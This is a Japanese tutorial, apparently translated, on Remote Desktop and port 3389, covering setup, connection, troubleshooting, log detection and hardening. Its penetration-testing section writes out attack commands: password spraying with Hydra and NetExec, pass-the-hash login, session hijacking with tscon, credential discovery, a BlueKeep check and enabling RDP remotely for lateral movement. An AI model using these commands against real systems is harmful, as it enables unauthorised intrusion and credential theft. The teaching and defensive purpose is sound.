---
title: リモートデスクトップ（RDP）とポート3389の使い方
description: リモートデスクトップ（RDP）の仕組み、ポート3389の設定と接続方法、攻撃を受けやすい点と防御策をわかりやすく解説します。
image: /porta-3389-rdp.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - rdp
  - bluekeep
slug: remote-desktop-rdp-port-3389
keyword: リモートデスクトップ
ai_label: translated
---
RDP（Remote Desktop Protocol）は、ポート3389を使って離れた場所からWindowsパソコンを操作するためのプロトコルです。ここでは、リモートデスクトップを有効にする方法、各OSからの接続、ペネトレーションテストでどのように攻撃されるか、そして安全な閉じ方を説明します。

## リモートデスクトップ（RDP）とは

RDPは**Remote Desktop Protocol**の略で、Microsoftが離れた場所からPCを使うために開発したプロトコルです。画面を見て、マウスを動かし、プログラムを開けます。まるでそのPCの前に座っているかのように操作できます。Windowsでは、この機能の名前が**リモートデスクトップ**です。

サーバーを管理する技術者や、在宅勤務で会社のPCに入る人がよく使います。だからこそ攻撃者も狙います。有効なパスワードを1つ手に入れれば、デスクトップ全体を操作できてしまうからです。

![ポート3389を通るRDP接続](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDvoh6rliIbjga5QQyB8IOODquODouODvOODiFBDJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IOODneODvOODiDMzODnjgbjjga7mjqXntpropoHmsYImcXVvdDssICZxdW90OzIgJmd0OyAxIHwg44Om44O844K244O85ZCN44Go44OR44K544Ov44O844OJ44KS5rGC44KB44KLJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IOOCreODvOODnOODvOODieOBqOODnuOCpuOCuSZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCDnlLvpnaLjga7mmKDlg48mcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzkzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iMzgxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iMzgxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTQ4LjU4OCIgeT0iODkiIHdpZHRoPSIyNjIuODI0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiDjg53jg7zjg4gzMzg544G444Gu5o6l57aa6KaB5rGCPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMzgiIHgyPSI0MTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjExMi4zNzkiIHk9IjE2MiIgd2lkdGg9IjMzNS4yNDIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIOODpuODvOOCtuODvOWQjeOBqOODkeOCueODr+ODvOODieOCkuaxguOCgeOCizwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjExIiB4Mj0iMTUwIiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNzAuMTU5IiB5PSIyMzUiIHdpZHRoPSIyMTkuNjgyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiDjgq3jg7zjg5zjg7zjg4njgajjg57jgqbjgrk8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjI4NCIgeDI9IjQxMCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjA4LjY3OSIgeT0iMzA4IiB3aWR0aD0iMTQyLjY0MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMzMCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4g55S76Z2i44Gu5pig5YOPPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIzNTciIHgyPSIxNTAiIHkyPSIzNTciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7oh6rliIbjga5QQzwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPuODquODouODvOODiFBDPC90ZXh0Pgo8L3N2Zz4K)

## RDPのポート：3389のTCPとUDP

デフォルトのポートは**3389**です。接続を確立するだけならTCPで足ります。UDPは、使える場合に画面をより滑らかにします。

インターネット上では、多くの人がポート番号を別の番号に変えています。たとえば33389番です。ボットによるノイズは減りますが、スキャンすれば、それでも見つかります。

## Windows 11・10でリモートデスクトップを有効にする方法

接続される側のPCには**Windows Pro**、またはビジネス向けのエディションが必要です。接続する側のPCは、Homeを含むどのエディションでも構いません。

1. **設定 → システム → リモートデスクトップ**を開きます。
2. 項目をオンにして、**確認**を押します。
3. ページに表示されるPC名を控えます。
4. リモートデスクトップで接続できるユーザーを選びます。管理者は最初から接続できます。

> 自宅のルーターでポート3389を外部に開けないでください。まずVPNを使い、そのあとでリモートデスクトップを使います。

### Windows HomeでRDP Wrapperを使うべきか

**RDP Wrapper**は、Home版でリモートデスクトップを有効にしようとする非公式のプログラムです。おすすめはしません。最後に公開されたバージョンは2017年のもので、Windowsの更新後に動かなくなることがあり、一部のウイルス対策ソフトが削除します。Windows Proに切り替えるか、別のリモート操作ソフトを使うほうが良いです。

## Windows、Mac、LinuxからRDPで接続する方法

| 接続元 | 使うもの |
| --- | --- |
| Windows | **リモートデスクトップ接続**（インストール済み）。検索欄に`mstsc`と入力します |
| Mac、iPhone、iPad | **Windows App**（Microsoft製） |
| Android | **Remote Desktop**（Microsoft製） |
| Linux | FreeRDPまたはRemmina |

Windowsでは、ターミナルからも接続できます。ポートが違う場合は、コロンのあとに書きます：

```bash
# Windowsパソコン（Windows Proが必要）
mstsc /v:192.168.56.20
# 3389以外のポート
mstsc /v:192.168.56.20:3390
```

LinuxでFreeRDPを使う場合は次のとおりです：

```bash
# KaliとUbuntu
sudo apt install freerdp2-x11
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /cert:tofu
```

`/cert:tofu`は、初回に証明書を受け入れ、あとで変わったときに警告します。ガイドではよく`/cert:ignore`が出てきます。これは警告をすべて消すので、検証環境でだけ使ってください。

### RDP用の無料プログラム

| プログラム | 用途 |
| --- | --- |
| **Remote Desktop Connection Manager** | Microsoft製でWindows用です。多くのサーバーを整理して管理できます |
| **Remmina** | Linux用です。RDP、VNC、SSHを1つのウィンドウから開けます |
| **Apache Guacamole** | 自分のサーバーを経由して、RDPをブラウザ内で開きます |
| **Chromeリモートデスクトップ** | Googleのサービスです。**RDPは使わず**、ポート3389も使いません。スマートフォンやWindows Homeでも便利です |

**Ctrl+Alt+Del**は自分のPCで動作し、リモート先では動きません。Windowsからの接続では、リモートデスクトップのセッション内で**Ctrl+Alt+End**を押します。

### Ubuntuでリモートデスクトップ接続を受ける方法

逆の方向もあります。RDPでLinuxのコンピューターに入ることもできます。`sudo apt install xrdp`で**xrdp**サーバーをインストールします。デスクトップ環境があらかじめ入っている必要があります。そのあとは、Windowsから通常のPCと同じように接続します。

### RDPでファイルを転送する

最も手早いのはコピーと貼り付けです。大きなファイルは、自分のPCのフォルダーを接続します。セッション内ではディスクとして表示されます。

```bash
# ローカルのフォルダーtoolsを接続。セッション内ではディスクとして表示
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /drive:tools,/home/kali/tools +clipboard
```

Windowsでは、同じ設定が**オプションの表示 → ローカル リソース → 詳細 → ドライブ**にあります。信頼できるコンピューターでだけ行ってください。リモート側を管理している人は、接続したフォルダーを読み取れます。

## RDPのポートを変更する

まず、管理者としてPowerShellを開き、現在使われている番号を確認します：

```bash
Get-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber'
```

次に、新しい番号を選び、ファイアウォールで開けます：

```bash
$port = 3390
Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber' -Value $port
New-NetFirewallRule -DisplayName 'RDP TCP 3390' -Direction Inbound -Protocol TCP -LocalPort $port -Action Allow
New-NetFirewallRule -DisplayName 'RDP UDP 3390' -Direction Inbound -Protocol UDP -LocalPort $port -Action Allow
```

PCを再起動してから、ポート番号を付けて接続します。番号の変更は**防御にはなりません**。自動化された試行を減らすだけです。

## RDPファイルとは？危険なのはどんなときか

`.rdp`ファイルには、接続の設定が入っています：アドレス、ユーザー、画面、共有するディスクなどです。ダブルクリックするだけで接続されます。

これはフィッシングでもよく使われる手口です。`.rdp`ファイルがメールで届き、それを開くと、PCが攻撃者のサーバーに接続し、**ディスクとクリップボードを共有してしまいます**。2026年4月以降、Windowsは警告画面を表示し、共有は初期状態でオフのままになります。必要な共有だけをオンにしてください。

ファイルを自分で配布するなら、署名してください。1つ目のコマンドは署名を試し、2つ目のコマンドは署名をファイルに書き込みます：

```bash
rdpsign /sha256 CERTIFICATE_THUMBPRINT /l office.rdp
rdpsign /sha256 CERTIFICATE_THUMBPRINT office.rdp
```

署名は、ファイルを作成した人を示すものです。サーバーが安全であることを示すわけではありません。

## RDP、VNC、RDS、VPNの違い

| 名前 | 概要 | 使う場面 |
| --- | --- | --- |
| **RDP** | PCを離れた場所から使うためのMicrosoftのプロトコル | Windowsで作業する |
| **RDS** | 多数のユーザーにデスクトップとプログラムを提供するWindows Serverの機能。RDPを使います | 多くのユーザーがいる企業 |
| VNC | ほとんどのシステムの画面を表示します | PCの前にいる人へのサポート |
| **VPN** | PCを画面ではなくネットワークに接続します | RDPを使う前に社内ネットワークへ入る |

## リモートデスクトップに接続できないときの確認事項

接続できないときは、リモート先のコンピューターで管理者として次のコマンドを実行し、状態を確認してください：

```bash
# 0 = リモートデスクトップ有効、1 = 無効
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections
# rdp-tcpの行がリッスン状態である必要あり
qwinsta
# このポートを使っているプロセス
netstat -ano | findstr ":3389"
```

| 問題 | 考えられる原因 | 対処 |
| --- | --- | --- |
| 接続がタイムアウトする | ファイアウォール、PCの電源オフ、アドレスの誤り | 同じネットワークからポートに応答があるか確認します |
| Macやスマートフォンでエラー`0x204` | リモートPCが応答しない | リモートデスクトップが有効か、ファイアウォールで通しているか確認します |
| `fDenyTSConnections`が1に戻る | グループポリシーが書き換えている | レジストリではなくグループポリシーを変更します |
| `rdp-tcp`がリッスンしていない | TermServiceサービスが停止している | サービスを再起動します |
| パスワードが拒否される | ユーザーが許可されていない、またはパスワードが空 | Remote Desktop Usersグループに追加します |

## ペネトレーションテストでのRDP：ポート3389

最初の作業は、ポートの向こうに何があり、どの認証方式を受け付けるかを把握することです：

```bash
nmap -Pn -sV -p 3389 --script rdp-enum-encryption,rdp-ntlm-info 192.168.56.20
```

```text
PORT     STATE SERVICE       VERSION
3389/tcp open  ms-wbt-server xrdp
| rdp-enum-encryption: 
|   Security layer
|     CredSSP (NLA): SUCCESS
|     CredSSP with Early User Auth: SUCCESS
|     Native RDP: SUCCESS
|     RDSTLS: SUCCESS
|     SSL: SUCCESS
|   RDP Encryption level: High
|     128-bit RC4: SUCCESS
|_  RDP Protocol Version:  RDP 5.x, 6.x, 7.x, or 8.x server
```

これはこちらで用意したLinuxテストサーバーの結果です。**NLA**（デスクトップの前に行う認証）は有効ですが、昔ながらの方式である**Native RDP**も残っています。このサーバーは両方を受け付けます。CredSSPしか見えない場合、NLAは必須です。Windowsでは、スクリプト`rdp-ntlm-info`でパスワードなしにコンピューター名、ドメイン、バージョンを取得できます。

### パスワードを試すときに結果を見誤らない方法

検証環境では、ユーザー`prova`に対してHydraに3つのパスワードを与えました。正しいのは3つ目だけでした。

```bash
hydra -t 1 -l prova -P passwords.txt rdp://192.168.56.20
```

```text
[WARNING] the rdp module is experimental. Please test, report - and if possible, fix.
[3389][rdp] host: 127.0.0.1   login: prova   password: sbagliata1
1 of 1 target successfully completed, 1 valid password found
```

Hydraは`sbagliata1`を有効と報告しましたが、これは**誤り**でした。そのRDPモジュールは実験的で、このサーバーでは混乱します。ルールは簡単です。実際にログインできて初めて、結果を有効とみなします。

Windowsドメインでは、**1つのパスワードを多くのユーザーに試す**方法が向いています。アカウントをロックしないためです：

```bash
# 多数のユーザーに1つのパスワード
nxc rdp 192.168.56.0/24 -u users.txt -p 'Spring2027!' --continue-on-success
# 既知の組み合わせ：1行目は1行目と対応
nxc rdp 192.168.56.0/24 -u users.txt -p passwords.txt --no-bruteforce
```

先に、アカウントのロックポリシーを確認してください。何回失敗するとロックされ、どのくらい続くかです。有効な認証情報が見つかったら、NetExecでスクリーンショットを証拠として保存できます：

```bash
# ログイン後の画面
nxc rdp 192.168.56.20 -u alice -p 'Spring2027!' --screenshot --screentime 5
```

### Restricted Adminを使ってハッシュでログインする

通常、RDPには本当のパスワードが必要です。コンピューターで**Restricted Admin**モードが有効なら、管理者のNTLMハッシュだけで足ります。デスクトップで行うpass the hashのようなものです：

```bash
xfreerdp /v:192.168.56.20 /u:administrator /pth:8846f7eaee8fb117ad06bdd830b7586c
```

これが無効で、すでに別の管理者アクセスがある場合は、次の値を変更します。レポートに記載し、最後に元に戻してください：

```bash
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /d 0 /t REG_DWORD
```

### RDPハイジャック：他人のセッションを奪う

ログオフせずにウィンドウを閉じた人のセッションは開いたままになります。**SYSTEM**の権限があれば、その人のパスワードなしで引き継げます：

```bash
# 接続中のユーザーとそのID
query session
# SYSTEMから：セッション2を自分のセッションに移す
tscon 2 /dest:rdp-tcp#5
```

そのリストにドメイン管理者がいれば、ネットワーク全体への道が見つかったことになります。その認証情報はメモリ上にまだ残っている場合があり、Mimikatzが読み取ります。

### 保存された認証情報と忘れられたファイル

ログイン後、ユーザーが何を保存したかを確認します：

```bash
# ユーザーが保存した認証情報
cmdkey /list
# ユーザーフォルダー内の接続ファイル
dir C:\Users\*.rdp /s /b
```

`cmdkey`は、サーバーとユーザーの名前を表示しますが、パスワードは表示しません。ただし、次にどこを調べればよいかが分かります。

### BlueKeep：CVE-2019-0708の脆弱性を確認する

**BlueKeep**は、パスワードなしでコードを実行できる脆弱性です。更新されていないWindows XP、Vista、7、Server 2003、2008、2008 R2に影響します。Windows 8、Server 2012、それ以降のバージョンは影響を受けません。このモジュールは確認だけを行います：

```bash
msfconsole -q
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS 192.168.56.20
run
```

確認だけで止めてください。エクスプロイトはサーバーをブルースクリーンで停止させる可能性があります。顧客から書面で依頼された場合にだけ実行してください。

### 内部ネットワーク内のRDPに到達する

多くの場合、3389は外部からは閉じられ、内部では開いています。途中にあるマシンへの[SSH](/ja/articles/ssh/)アクセスがあれば、トンネルを作ります：

```bash
ssh -L 13389:10.10.20.5:3389 alice@192.168.56.10
xfreerdp /v:127.0.0.1:13389 /u:bob
```

そこから横展開が始まります。有効な認証情報を使って、あるコンピューターから別のコンピューターへ移ります。管理者のターミナルはあるのにRDPが無効な場合は、次のコマンドで有効にできます：

```bash
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="@FirewallAPI.dll,-28752" new enable=Yes
```

これは目立つ変更です。ターミナルだけで済むなら、WinRMのほうが目立ちません。

### 固定キー（Sticky Keys）：ログイン画面のバックドア

Shiftキーを5回押すと、Windowsは`sethc.exe`を開きます。すでに管理者権限を持つ人は、その代わりにコマンドプロンプトが、ログイン前にSYSTEM権限で起動するように設定できます。これは**後で再侵入する**ための既知の手口です。誰かがこれを行ったか確認してください：

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe"
```

`Debugger`という値が出てきたら、誰かがそのプログラムの起動先をすり替えています。また、`sethc.exe`がまだMicrosoftが署名したファイルであるかも確認してください。

## ログでRDPへの攻撃を見分ける

| イベント | 意味 | 注意すべき場合 |
| --- | --- | --- |
| **4624** タイプ10 | リモートデスクトップによるログインに成功 | 時刻や送信元アドレスがいつもと違う |
| **4625** | ログイン失敗 | 数分で多数の失敗。NLAを使うと、タイプ3が表示されることがあります |
| **4778** | セッションの再開 | 新たなログインなしの再接続 |
| **4779** | セッションの切断 | 時系列の再構成に役立つ |

```bash
# RDPログインの成功：日時、ユーザー、接続元アドレス
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} -MaxEvents 2000 |
  Where-Object { $_.Properties[8].Value -eq 10 } |
  Select-Object TimeCreated, @{n='User';e={$_.Properties[5].Value}}, @{n='IP';e={$_.Properties[18].Value}}
# 失敗したログインをアドレスごとに集計
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 2000 |
  Group-Object { $_.Properties[19].Value } | Sort-Object Count -Descending
```

最も明確な兆候は、イベントの並びです。同じアドレスからの多数の**4625**の後に、成功した**4624**が続くことです。Terminal Servicesのログには、接続と切断の記録も残ります：

```bash
Get-WinEvent -LogName 'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational' -MaxEvents 20 |
  Select-Object TimeCreated, Id, Message
```

## RDPを安全に設定する方法

- **3389を絶対にインターネットへ公開しないでください。** VPNまたはリモートデスクトップゲートウェイを経由させます。
- 外部からのすべてのアクセスには**二要素認証**（MFA）を使います。
- **NLAを必須**にし、ログイン後にだけデスクトップが開くようにします。
- Remote Desktop Usersグループには**必要最小限のユーザー**だけを入れます。毎月確認します。
- 数回の失敗後に**アカウントをロック**し、ローカル管理者ごとに異なるパスワードを使います。
- 切断されたセッションは、短時間で自動的に終了させます。セッションの盗用を防ぎます。
- **ファイアウォール**で、管理者のアドレスからのみ応答するようにします。
- **更新プログラム**を適用し、必要のない場所ではRDPをオフにします。

サーバーを管理する人は、**Remote Credential Guard**を使ってください：`mstsc /remoteGuard`。認証情報は自分のPCに残るため、侵害されたサーバーが盗むことはできません。Kerberosで動作します。つまりドメイン内で使えます。

## よくある質問

**RDPは安全ですか？** はい、ただし保護された最新のネットワーク内で、NLAと二要素認証を使う場合に限ります。パスワード1つだけでインターネットに公開すると、狙われやすい標的の1つになります。

**RDPはVPNと同じですか？** いいえ。RDPは1台のコンピューターを操作するもので、VPNはネットワークに接続するものです。両方を一緒に使うことがよくあります。

**RDPはTCPとUDPのどちらを使いますか？** 両方で、ポートは3389です。TCPは必須で、UDPは滑らかさを改善します。

**リモート操作中、接続先のPCの前にいる人に、操作内容は見えますか？** 通常は見えません。個人向けのWindowsでは、接続中は接続先のPCの画面がロックされます。

**RDPは無料で使えますか？** リモートデスクトップはWindows Proに含まれています。「free RDP」をうたうサイトには注意してください。提供されるのは他人のサーバーで、運営者がパスワードやファイルを見られます。

## 出典

- [Microsoft：リモートデスクトップの使い方](https://support.microsoft.com/en-us/windows/how-to-use-remote-desktop-5fe128d5-8fb1-7a23-3b8a-41e636865e8c)
- [Microsoft：リモートデスクトップのポートを変更する](https://learn.microsoft.com/en-us/windows-server/remote/remote-desktop-services/clients/change-listening-port)
- [Microsoft：リモートデスクトップのトラブルシューティング](https://learn.microsoft.com/en-us/troubleshoot/windows-server/remote/rdp-error-general-troubleshooting)
